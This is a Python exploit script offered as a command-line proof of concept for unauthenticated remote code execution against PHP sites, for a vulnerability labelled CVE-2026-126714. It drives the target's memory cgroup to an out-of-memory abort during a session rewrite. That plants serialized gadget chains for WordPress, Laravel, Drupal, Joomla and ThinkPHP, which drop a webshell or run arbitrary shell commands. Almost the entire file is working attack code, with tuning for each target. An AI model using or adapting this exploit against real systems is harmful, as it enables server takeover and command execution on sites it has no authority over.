#!/usr/bin/env python3
"""
100% remote (HTTP-only) exploit chain for CVE-2026-126714 (phpAfterShell).

Everything travels over plain HTTP to the target - no docker, no cgroup
access, no local file system access, and NO help from the target: the
bundled app exposes no diagnostic endpoint, no state dump and no helper
route. The interrupted pwrite() is produced the way a real remote
attacker does it: by driving the target's own memory-bounded cgroup
(e.g. a container with mem_limit) to the edge with held connections
while the victim request is inside its session rewrite.

Chain:
  1. carrier upload-progress request (held)      -> progress record on disk
  2. ordinary POST stores the gadget payload     -> C = [progress][bio]
  3. filler connections (held, HTTP only)        -> memory pressure
  4. replacement upload-progress request         -> victim rewrites the session
     + burst push to the fillers at the right moment:
       - reclaim evicts C's re-read page cache
       - the victim's own pwrite() then charges the evicted pages,
         exceeds the cgroup limit and is aborted mid-write
       - inode keeps R[0:k] || C[k:]
  5. consumer GET -> session_start() promotes the planted bytes into a
     live FileCache object -> __destruct drops a webshell  -> RCE
  6. GET /<random shell>?c=<command>             -> command output

All tuning runs off NATURAL signals only:
  - the victim connection's own end (eof/rst/timeout, and when it died)
  - PHP's "Failed to decode" warning on the consumer response
  - the webshell probe (a per-run random shell name, so a stale shell
    from another run can never fake a hit)

The pressure is searched with a bracket that slides toward the last
signal and then samples the band - the landing is stochastic at the
edges (the pre-victim state jitters between attempts), so walking the
band beats converging to a point.
"""
from __future__ import annotations

import random
import socket
import sys
import time
import urllib.parse  # noqa: F401  (vendored from upstream; upstream imports it and never uses it - annotated rather than removed so the file stays the upstream file)

import lab

# --- geometry (same layout as lab; see README for the derivation) ---------
# Per-filler field bytes (body < post_max_size). Four fillers instead of
# seven: each held filler is a live PHP worker (~3-4MiB of runtime and
# parse buffers that materialize only after the fillers open - measured
# in poc/charge_trace.py), and fewer of them shrinks that unmeasured term
# and the pressure band's spread.
N_FILLERS = 4
ACTIVE_FILLERS = N_FILLERS    # per-chain override (wordpress uses 8)
F_MAX = 7_000_000              # per-filler field bytes (body < post_max_size)
P_CARRIER_PROGRESS = 336       # carrier progress record length (fixed layout)
P_START = P_CARRIER_PROGRESS + len(b"bio|s:") + len(str(lab.L1)) + len(':"')
H_MIN, H_MAX = 0, 28_000_000   # pressure bracket bounds (h + 4 fillers
                               # must fit below post_max_size)
OUT_MARKER: str | None = None   # set by exploit() for output-based chains
                               # (wordpress, laravel): success marker
                               # echoed by system() from __destruct


# ------------------------------------------------------------------ HTTP I/O

def _conn(host: str, port: int) -> socket.socket:
    return socket.create_connection((host, port), timeout=15)


def filler_open(host: str, port: int) -> list[socket.socket]:
    """Open held MULTIPART requests with a non-file field.

    The field value is buffered by PHP's RFC1867 parser in process memory
    (anonymous, unreclaimable) as the bytes arrive - that is what makes the
    pressure stick. An urlencoded body would instead be spooled to disk by
    Apache and become reclaimable file cache, which evaporates the moment
    the victim's serialization triggers reclaim.
    """
    socks = []
    b = lab.BOUNDARY
    for i in range(ACTIVE_FILLERS):
        head = (
            f"POST /index.php HTTP/1.1\r\nHost: {host}\r\n"
            f"Content-Type: multipart/form-data; boundary={b}\r\n"
            f"Content-Length: {F_MAX + 256}\r\n"
            f"Connection: keep-alive\r\n\r\n"
            f"--{b}\r\n"
            f'Content-Disposition: form-data; name="f{i}"\r\n\r\n'
        ).encode()
        s = _conn(host, port)
        s.sendall(head)
        socks.append(s)
    return socks


def filler_push(socks: list[socket.socket], per_filler: int) -> int:
    """Send per_filler more bytes of the held field value to every filler,
    concurrently (the burst must land inside a ~10ms window)."""
    import concurrent.futures

    def push_one(s: socket.socket) -> int:
        sent = 0
        chunk = b"A" * 65536
        left = per_filler
        while left > 0:
            n = min(left, len(chunk))
            try:
                s.sendall(chunk[:n])
            except OSError:
                break
            sent += n
            left -= n
        return sent

    with concurrent.futures.ThreadPoolExecutor(max_workers=len(socks) or 1) as ex:
        return sum(ex.map(push_one, socks))


def victim_wait(s: socket.socket, timeout: float) -> tuple[str, float, bytes]:
    """Wait for the victim connection: eof / reset / timeout. Returns
    (event, elapsed_ms, first response bytes)."""
    t0 = time.monotonic()
    s.settimeout(timeout)
    first = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            if not first:
                first = c[:200]
        return "eof", (time.monotonic() - t0) * 1000, first
    except ConnectionResetError:
        return "rst", (time.monotonic() - t0) * 1000, first
    except socket.timeout:
        return "timeout", (time.monotonic() - t0) * 1000, first
    except OSError as e:
        return type(e).__name__, (time.monotonic() - t0) * 1000, first


def _dechunk(data: bytes) -> bytes:
    """Decode a Transfer-Encoding: chunked body (Apache uses it for CGI)."""
    out = b""
    i = 0
    while i < len(data):
        j = data.find(b"\r\n", i)
        if j < 0:
            break
        try:
            n = int(data[i:j], 16)
        except ValueError:
            return data
        if n == 0:
            break
        out += data[j + 2:j + 2 + n]
        i = j + 2 + n + 2
    return out or data


def http_get(host: str, port: int, path: str, sid: str | None = None,
             timeout: float = 15.0, cookie: str = "PHPSESSID") -> bytes:
    # Host must carry the port for non-standard ports (RFC 7230): without
    # it WordPress canonical-redirects (301, empty body) and the response
    # looks like a dead server to wait_server/consumer.
    host_hdr = host if port == 80 else f"{host}:{port}"
    extra = f"Cookie: {cookie}={sid}\r\n" if sid else ""
    req = (f"GET {path} HTTP/1.1\r\nHost: {host_hdr}\r\n{extra}"
           f"Connection: close\r\n\r\n").encode()
    s = _conn(host, port)
    s.sendall(req)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except (socket.timeout, OSError):
        pass
    s.close()
    if b"\r\n\r\n" not in data:
        return data
    head, _, body = data.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        return _dechunk(body)
    return body


def drupal_trigger(host: str, port: int, timeout: float = 15.0) -> bytes:
    """POST form_build_id=DrupalRCE to /?q=system/ajax - the documented
    second step of PHPGGC Drupal7/RCE1. The consumer's destructor has
    already stored the poisoned form in cache_form; rebuilding it runs
    #process -> drupal_process_attached -> system(). Returns the
    response body (command output first, then Drupal's error page)."""
    payload = b"form_build_id=DrupalRCE"
    host_hdr = host if port == 80 else f"{host}:{port}"
    req = (f"POST /?q=system/ajax HTTP/1.1\r\nHost: {host_hdr}\r\n"
           f"Content-Type: application/x-www-form-urlencoded\r\n"
           f"Content-Length: {len(payload)}\r\n"
           f"Connection: close\r\n\r\n").encode() + payload
    s = _conn(host, port)
    s.sendall(req)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except (socket.timeout, OSError):
        pass
    s.close()
    if b"\r\n\r\n" not in data:
        return data
    head, _, body = data.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        return _dechunk(body)
    return body


def consumer(host: str, port: int, sid: str, tries: int = 6,
             cookie: str = "PHPSESSID") -> bytes:
    """GET the consumer page with our sid - the request that makes the
    decoder materialise the planted object and fire its gadget.

    Requests '/' (not /index.php): WordPress canonical-redirects
    /index.php to / with an empty body, which would look like a dead
    server. '/' works on every target (DirectoryIndex).

    The response body carries the only textual natural signal: PHP's
    "Failed to decode" warning when the file is structurally broken.
    Retried through a target restart (the file survives any process
    death); an empty body means the child died mid-response.
    """
    for _ in range(tries):
        try:
            body = http_get(host, port, "/", sid=sid, cookie=cookie)
        except OSError:
            time.sleep(0.75)
            continue
        if body:
            return body
        time.sleep(0.5)
    return b""


def probe(host: str, port: int, cmd: str) -> bytes:
    """Probe this run's random webshell; b'' = no shell.

    None-returning transport errors are retried (the target may be
    restarting right after the OOM); a definite 404 is final for this
    attempt: the gadget already fired or it did not.
    """
    for _ in range(4):
        body = lab.probe_shell(port, cmd)
        if body is not None:
            return body
        time.sleep(0.75)
    return b""


# --------------------------------------------------------------- attempt

def build_payload() -> bytes:
    """Same plant as the local stages, for the remote geometry."""
    e_off = lab.e_offset()
    return lab.build_payload(P_START, e_off)


def attempt(host: str, port: int, h: int, c_len: int, r_len: int,
            cmd: str = "id", sid: str | None = None) -> dict:
    """One full remote attempt with pre-loaded pressure.

    Every verdict inside is a NATURAL signal - the target reports
    nothing. The attempt returns the raw observations; the driver maps
    them to a pressure direction (it is the only side that knows this
    run's timing distribution).
    """
    res = {"h": h, "cmd": cmd}
    j_cookie = None   # Joomla: discovered session cookie name (if any)

    # one session id for the whole run on WordPress: the carrier
    # rebuilds whatever the previous attempt left (self-healing), so
    # exactly one session file exists at a time instead of an
    # ever-growing pile whose page cache slides the baseline. The bare
    # app keeps a fresh sid per attempt - the behaviour the green CI
    # was validated with.
    if lab.GADGET == "wordpress":
        # one session file per run: the carrier rebuilds whatever the
        # previous attempt left (self-healing), instead of an
        # ever-growing pile whose page cache slides the baseline.
        sid = sid or lab.sid_new()
    else:
        # Drupal must NOT reuse: the victim's progress write fatals on
        # the previous attempt's leftover file state (measured: 63% of
        # reused-sid attempts die within 80ms vs 27% with a fresh sid).
        sid = lab.sid_new()
    res["sid"] = sid

    # carrier: the progress record the victim will rewrite. There is no
    # way to verify it over HTTP without an oracle - the timing is the
    # same contract the local stages use (hold, then store).
    carrier2 = None
    if lab.GADGET == "wordpress":
        # WordPress slashes every $_POST value (wp_magic_quotes), so the
        # payload rides an upload-progress filename instead - a channel
        # PHP writes raw (it unescapes \" itself; see lab.FILLUNIT for
        # the header-line piece constraint). Two carriers make the file
        # GROW during the pwrite: the victim rewrites the SMALL first
        # record (fresh page cache -> new memcg charge -> the OOM lands
        # inside the splice window), while the payload lives untouched
        # in the second record. A single record would give |R|-|C| < 0
        # (the STRUCT bytes) - the write would add no charge at all.
        # (Drupal's protected-property NULs cannot ride this channel:
        # the multipart HEADER parser cuts the line at the first NUL -
        # measured - so Drupal uses the bio body value below instead.)
        carrier, _ = lab.carrier_hold(sid)
        time.sleep(0.5)
        carrier2, _ = lab.carrier_hold(
            sid, filename=lab.filename_payload_wire().decode("latin-1"),
            cl=8_300_000, token=lab.TOKEN2)
        time.sleep(0.7)
        # tiny bio: only the '|' anchor the pad's key-scan ends on.
        lab.store_bio(sid, b"x")
    elif lab.GADGET == "laravel":
        # Same filecache geometry as the bare app - Laravel does not
        # slash input, so the bio payload arrives raw - but the store
        # goes through /bio with Laravel's CSRF round-trip.
        carrier, _ = lab.carrier_hold(sid)
        time.sleep(0.7)
        lab.laravel_store_bio(sid, build_payload())
    elif lab.GADGET == "joomla":
        # Bio geometry; the store goes through Joomla's own session
        # cookie (discovered from Set-Cookie - the name is a
        # per-installation hash) and is written by the lab's system
        # plugin on onAfterInitialise.
        carrier, _ = lab.carrier_hold(sid)
        time.sleep(0.7)
        j_cookie = lab.joomla_cookie_name(port)
        lab.joomla_store_bio(sid, build_payload(), j_cookie)
    else:
        carrier, _ = lab.carrier_hold(sid)
        time.sleep(0.7)
        lab.store_bio(sid, build_payload())
    time.sleep(0.3)

    fillers = filler_open(host, port)
    time.sleep(0.4)
    pushed = filler_push(fillers, h // ACTIVE_FILLERS)
    res["pushed"] = pushed
    time.sleep(0.4)                 # let the charge settle before the victim

    victim, _ = lab.replacement_hold(sid)
    ev, drop_ms, vresp = victim_wait(victim, timeout=3.0)
    res["victim"] = ev
    res["drop_ms"] = round(drop_ms, 1)
    if vresp:
        res["vresp"] = vresp[:80].decode(errors="replace")

    # Release the pressure BEFORE reading: the consumer has to read the
    # (up to 16 MiB) session file and must not OOM on the way. Only the
    # fillers are released - the victim/carrier stay open, since aborting
    # them would trigger PHP's upload-progress cleanup, which rewrites
    # the session and destroys the mixed state.
    for s in fillers:
        try:
            s.close()
        except OSError:
            pass
    time.sleep(0.3)

    # The consumer fires the gadget (if the splice materialised the
    # object); its body may carry PHP's decode warning.
    body = consumer(host, port, sid, cookie=j_cookie or "PHPSESSID")
    res["decode_failed"] = b"Failed to decode" in body
    res["consumer_ok"] = bool(body)

    if lab.GADGET == "drupal":
        # Drupal7/RCE1 is two-step: the consumer's __destruct only
        # poisons cache_form; the command runs when that poisoned form
        # is rebuilt through the AHAH endpoint (the chain's documented
        # trigger). The output is echoed before Drupal's own error
        # page, so the marker check runs on THIS response.
        body = drupal_trigger(host, port)

    if OUT_MARKER:
        # Output-based chain (system() from __destruct at shutdown):
        # the command output + marker are appended to THIS response, so
        # the consumer body itself is the positive signal - no shell
        # file exists anywhere in this mode.
        marker_at = body.find(OUT_MARKER.encode())
        if marker_at >= 0:
            # The command output is appended after the page's closing
            # tag and BEFORE the marker; a framework may then render
            # its own error page (Laravel appends a full HTML exception
            # response AFTER the marker), so anchor on the last
            # </html> that precedes the marker instead of the last one
            # in the body (which lands inside that trailing page and
            # yields an empty output).
            html_end = body.rfind(b"</html>", 0, marker_at)
            start = html_end + len(b"</html>") if html_end >= 0 else 0
            res["output"] = body[start:marker_at].strip().decode(
                errors="replace")
            res["hit"] = True
        else:
            res["hit"] = False
    else:
        # FileCache mode: the only positive signal is this run's random
        # shell (a stale shell can never fake a hit).
        out = probe(host, port, cmd)
        res["hit"] = bool(out)
        if out:
            res["output"] = out.decode(errors="replace")

    for s in [carrier, carrier2, victim]:
        if s is None:
            continue
        try:
            s.close()
        except OSError:
            pass
    time.sleep(0.3)
    return res


# --------------------------------------------------------------- driver

def wait_server(host: str, port: int, timeout: float = 20.0) -> bool:
    """Wait until the target answers a real HTTP request.

    A bare connect is not enough: right after a restart the kernel can
    accept into the backlog before apache's accept loop runs, and the
    first send then dies with EPIPE (each occurrence burned an attempt).
    """
    t0 = time.monotonic()
    while time.monotonic() - t0 < timeout:
        try:
            if http_get(host, port, "/", timeout=3):
                # WordPress-only warm-up (pure HTTP - any client can do
                # this): fetch a spread of the target's URLs so its code
                # page cache is both STEADY (same state before every
                # attempt) and HOT. Hot pages live on the active list and
                # resist reclaim, which shrinks the evictable "shock
                # absorber" that otherwise races the write's charge on
                # heavy targets (WordPress loads ~70% more code than the
                # bare app). The bare-app targets do not need it and the
                # extra requests only churn their worker pool.
                if lab.GADGET == "wordpress":
                    for path in ("/", "/wp-login.php", "/wp-admin/",
                                 "/wp-json/", "/?feed=rss2"):
                        try:
                            http_get(host, port, path, timeout=3)
                        except OSError:
                            pass
                return True
        except OSError:
            pass
        time.sleep(0.5)
    return False


def _derive(res: dict) -> tuple[str, float]:
    """Map natural signals to a pressure direction.

      hit                 -> won (handled by the caller)
      decode warning      -> structurally broken file: no trustworthy
                             direction, hold the pressure
      victim timeout      -> the write completed: the limit was never
                             crossed -> pressure too low
      victim died <=250ms -> the OOM struck during serialisation, long
                             before the pwrite finished (early: pressure
                             too high)
      victim died > 250ms  -> the death outlived a full serialisation
                             plus part of the write (late: the crossing
                             happened, but past the window)

    250ms comes from the measured death distributions on every target so
    far: early deaths land at 7-108ms (a 16MiB serialisation cannot
    finish faster) and late deaths at >=1.2s. An adaptive split was tried
    first and collapses when the data clusters - it misclassified the
    runner's 7-29ms early deaths as late, which thrashed the pressure
    upward for a whole run.
    """
    if res.get("decode_failed"):
        return "noise", 0.0
    if res.get("victim") == "timeout":
        return "nooom", 0.0
    if res.get("victim") in ("eof", "rst"):
        ms = float(res.get("drop_ms") or 0.0)
        if lab.GADGET == "wordpress":
            # WordPress's phases are far slower than the bare app's: the
            # page load + serialisation alone measures ~0.5-1.1s (the
            # bare app finishes them in 7-108ms), and a pwrite death
            # lands at >=1.4s. Deaths under 150ms cannot be an OOM at
            # all - the charge has not crossed yet - they are apache's
            # watchdog restarting the master after the PREVIOUS attempt's
            # kill: hold the pressure instead of thrashing the bracket.
            if ms <= 150.0:
                return "noise", ms
            return ("early", ms) if ms <= 1100.0 else ("late", ms)
        return ("early", ms) if ms <= 250.0 else ("late", ms)
    return "noise", 0.0


def exploit(host: str, port: int, command: str, max_attempts: int = 40,
            verbose: bool = True, chain: str = "filecache") -> dict:
    lab.set_geometry("big")     # victim RSS must beat the apache master
    lab.HOST, lab.PORT = host, port
    lab.set_shell(lab.new_shell_name())   # per-run shell: no stale hits
    global OUT_MARKER, ACTIVE_FILLERS
    if chain == "wordpress":
        # Real WordPress core gadget (WP_HTML_Token): its __destruct
        # runs "<command>;echo <marker>" via system(); the marker in
        # the consumer response is the positive signal. No shell file.
        OUT_MARKER = f"PWNED{random.randrange(1 << 40):010x}"
        lab.set_gadget("wordpress", f"{command};echo {OUT_MARKER}")
        # shift LEN2 so the payload's structural tail starts exactly on a
        # FILLUNIT (5120B) header-line piece boundary - PHP would
        # otherwise truncate the multi-MB filename mid-payload (see
        # lab.FILLUNIT)
        lab.wp_align_geometry()
        # WP's resting charge (small pool + ~20MiB code cache) pushes
        # the landable band up to h in (32, 40): 8 fillers give a
        # 56MiB pressure range and an 8MiB-wide band (vs jitter ~2MiB).
        ACTIVE_FILLERS = 8
    elif chain == "laravel":
        # PHPGGC Laravel/RCE9 from the framework's own vendor tree:
        # PendingBroadcast::__destruct -> system("<cmd>;echo <marker>"),
        # marker in the consumer response. Same splice/bio geometry as
        # the bare app (Laravel does not slash input).
        OUT_MARKER = f"PWNED{random.randrange(1 << 40):010x}"
        lab.set_gadget("laravel", f"{command};echo {OUT_MARKER}")
        ACTIVE_FILLERS = N_FILLERS
    elif chain == "drupal10":
        # PHPGGC Guzzle/FW1 from Drupal's own vendor tree (guzzle
        # ships with core): FileCookieJar::__destruct writes this run's
        # random webshell; the hit signal is the probe of that shell
        # (FileCache flow - no marker). Bio geometry: the target's
        # settings.php snippet stores the field.
        OUT_MARKER = None
        lab.set_gadget("drupal10")
        ACTIVE_FILLERS = N_FILLERS
    elif chain == "thinkphp":
        # PHPGGC ThinkPHP/RCE3 from ThinkPHP's own vendor tree
        # (league/flysystem + think\Validate): Psr6Cache::__destruct ->
        # system("<cmd>;echo <marker>"), marker read from the consumer
        # response. Bio geometry (ThinkPHP never touches PHP's native
        # session module, so the default PHPSESSID flow works as-is).
        OUT_MARKER = f"PWNED{random.randrange(1 << 40):010x}"
        lab.set_gadget("thinkphp", f"{command};echo {OUT_MARKER}")
        ACTIVE_FILLERS = N_FILLERS
    elif chain == "joomla":
        # PHPGGC Joomla/FW1 from Joomla's own CMS tree: the consumer's
        # __destruct writes this run's random webshell; the hit signal
        # is the probe of that shell (FileCache flow - no marker).
        OUT_MARKER = None
        lab.set_gadget("joomla")
        ACTIVE_FILLERS = N_FILLERS
    elif chain == "drupal":
        # PHPGGC Drupal7/RCE1 from Drupal core (SchemaCache): the
        # consumer's __destruct poisons cache_form, the trigger request
        # (/?q=system/ajax) runs system("<cmd>;echo <marker>") - the
        # marker is read from the TRIGGER response. Bio geometry (the
        # payload's protected-property NULs cannot survive a multipart
        # header line); the target's settings.php stores the field.
        OUT_MARKER = f"PWNED{random.randrange(1 << 40):010x}"
        lab.set_gadget("drupal", f"{command};echo {OUT_MARKER}")
        ACTIVE_FILLERS = N_FILLERS
    else:
        OUT_MARKER = None
        lab.set_gadget("filecache")
        ACTIVE_FILLERS = N_FILLERS
    c_len = P_START + lab.L1 + 2
    r_len = (len(lab.r_prefix()) + lab.LEN2 + len(lab.r_suffix())
             + lab.L1 + 17)
    if verbose:
        print(f"[*] target {host}:{port}  |C|={c_len} |R|={r_len} "
              f"window=[{lab.f_offset()}, {lab.e_offset()}) "
              f"k_target={lab.k_target()} chain={chain} "
              f"shell={lab.shell_path()}")

    # Pre-loaded pressure H (anonymous, held in PHP's multipart parser).
    # The pre-victim state (baseline + filler runtimes + file cache)
    # jitters between attempts, so the landable band moves: bisect it
    # early (pressure too high) against late/nooom (too low), slide a
    # collapsed bracket toward the last signal instead of freezing, and
    # once narrow, SAMPLE the band - within it the landing is stochastic.
    h = 16_000_000
    h_min, h_max = H_MIN, H_MAX
    if chain == "wordpress":
        h_max = 56_000_000       # 8 fillers x 7MiB (see ACTIVE_FILLERS)
    lo, hi = h_min, h_max      # bracket around the landable pressure
    # Never sample narrower than the band: the bare-app targets have a
    # wide band (4MiB); WordPress's landable slice sits under ~1MiB
    # (its heavy baseline pushes the band down to h in (0, ~1M)).
    # Sampling floor: never narrow below band + jitter. WordPress's
    # absorber (cold source page-cache) jitters +-2-4MiB per attempt -
    # MORE than the h steps - so a converged 1MiB window samples a band
    # that has already moved (measured: 237 in-zone samples, 0 hits).
    # 14MiB = the 8MiB k-window + the jitter always stays covered.
    MIN_W = 14_000_000 if chain == "wordpress" else 4_000_000
    last_signal = None         # "early" = too high | "low" = too low
    # WordPress cannot be bisected: its death signals do not separate
    # "pressure too high" from "past the window" (measured: no-write
    # deaths 1.36-1.89s vs in-write deaths 1.62-1.90s - fully
    # overlapping), so steering on them thrashes the bracket. The
    # landing is stochastic anyway and the landable band is only
    # ~7MiB of h, so sample the whole plausible range uniformly.
    # Laravel, Drupal and ThinkPHP measure the same way (at one h both
    # "early" and "late" occur across attempts: the reclaimable
    # file-cache cushion jitters +-5MiB per attempt, wider than the
    # bisection's h steps - a converged bracket just oscillates
    # between the signals).
    uniform = chain in ("wordpress", "laravel", "drupal", "thinkphp")

    run_sid = lab.sid_new()   # reused by every attempt (see attempt())

    for i in range(1, max_attempts + 1):
        if not wait_server(host, port):
            return {"error": "server unreachable"}
        try:
            res = attempt(host, port, h, c_len, r_len, command, run_sid)
        except OSError as e:
            # Transient connection loss (e.g. the target is restarting after
            # an OOM): wait for it to come back and retry instead of dying.
            if verbose:
                print(f"    attempt {i}: connection error "
                      f"({type(e).__name__}) - waiting for target")
            wait_server(host, port, timeout=30)
            continue
        if res.get("hit"):
            if verbose:
                print(f"[+] RCE on attempt {i}: "
                      f"{res.get('output', '').strip()[:200]!r}")
            return res

        out, _when = _derive(res)
        res["outcome"] = out
        if verbose:
            print(f"    attempt {i}: {res}")

        if out == "early":
            # OOM before the write: pressure too high
            hi = h
            last_signal = "early"
        elif out in ("late", "nooom"):
            # the write ran past the window (or never aborted): the
            # pressure is too low
            lo = h
            last_signal = "low"
        # noise (decode warning, odd victim event): hold the bracket

        # A collapsed bracket must slide toward the last signal instead
        # of freezing at one edge: inside the flip zone the SAME h can
        # report early on one attempt and nooom on the next (the state
        # jitters), so point convergence stalls.
        if lab.GADGET == "wordpress":
            # WordPress-only refinements (the bare-app trajectory stays
            # byte-identical): sliding on a noise walks lo/hi toward
            # whichever edge the random draw touched (measured: repeated
            # <=150ms watchdog deaths at h_max froze the search in the
            # storm zone), and at an edge the window must widen inward
            # instead of collapsing to a point.
            if out in ("early", "late", "nooom") and hi - lo < MIN_W:
                if last_signal == "early":
                    hi = min(h_max, h)
                    lo = max(h_min, hi - MIN_W)
                elif last_signal == "low":
                    lo = max(h_min, min(h, h_max - MIN_W))
                    hi = min(h_max, lo + MIN_W)
        elif hi - lo < MIN_W:
            if last_signal == "early":
                hi = min(h_max, h)
                lo = max(h_min, hi - MIN_W)
            elif last_signal == "low":
                lo = max(h_min, h)
                hi = min(h_max, lo + MIN_W)
        # coarse bisection to find the zone, then sample the band
        if uniform:
            # Observed landable zones: WordPress (mem_limit 172m) h in
            # ~[38M, 54M]; Laravel (mem_limit 112m) h in ~[6M, 18M]
            # (below it the write finishes uncrossed - nooom; above it
            # the charge crosses during the parse surge - early).
            # Sampling outside only wastes attempts.
            if chain == "wordpress":
                zone = (38_000_000, 54_000_000)
            elif chain == "drupal":
                zone = (13_000_000, 23_000_000)
            elif chain == "drupal10":
                zone = (6_000_000, 18_000_000)
            elif chain == "thinkphp":
                zone = (18_000_000, 30_000_000)
            else:
                zone = (6_000_000, 18_000_000)
            h = random.randint(max(int(h_min), zone[0]),
                               min(int(h_max), zone[1]))
        elif hi - lo >= MIN_W * 2:
            h = (lo + hi) // 2
        else:
            h = random.randint(int(lo), int(hi))

    return {"error": "no hit within attempt budget"}


def main() -> int:
    import argparse
    p = argparse.ArgumentParser(
        prog="phpaftershell-poc",
        description="Unauthenticated RCE against CVE-2026-126714 "
                    "(phpAfterShell) over plain HTTP.",
        epilog="example:\n  phpaftershell-poc "
               "--target http://127.0.0.1:8087 --command 'id'\n",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--target", required=True,
                   help="base URL of the target, e.g. http://127.0.0.1:8087")
    p.add_argument("--command", required=True,
                   help="shell command to run on the target")
    p.add_argument("--attempts", type=int, default=40,
                   help="maximum interruption attempts (default 40)")
    p.add_argument("--chain",
                   choices=("filecache", "wordpress", "laravel", "drupal",
                            "drupal10", "joomla", "thinkphp"),
                   default="filecache",
                   help="planted gadget: the lab's FileCache (default), "
                        "WordPress core (WP_HTML_Token), Laravel's vendor "
                        "tree (PHPGGC Laravel/RCE9), Drupal core "
                        "(PHPGGC Drupal7/RCE1), Drupal 10's vendor tree "
                        "(PHPGGC Guzzle/FW1), Joomla core "
                        "(PHPGGC Joomla/FW1) or ThinkPHP's vendor tree "
                        "(PHPGGC ThinkPHP/RCE3)")
    p.add_argument("-q", "--quiet", action="store_true")
    a = p.parse_args()

    t = a.target.rstrip("/")
    if "://" not in t:
        t = "http://" + t
    hostport = t.split("://", 1)[1]
    host, _, port = hostport.partition(":")
    port = int(port or 80)

    res = exploit(host, port, a.command, a.attempts,
                  verbose=not a.quiet, chain=a.chain)
    if res.get("error"):
        print(f"[!] {res['error']}")
        return 2
    print(res.get("output", "").strip())
    return 0


if __name__ == "__main__":
    sys.exit(main())
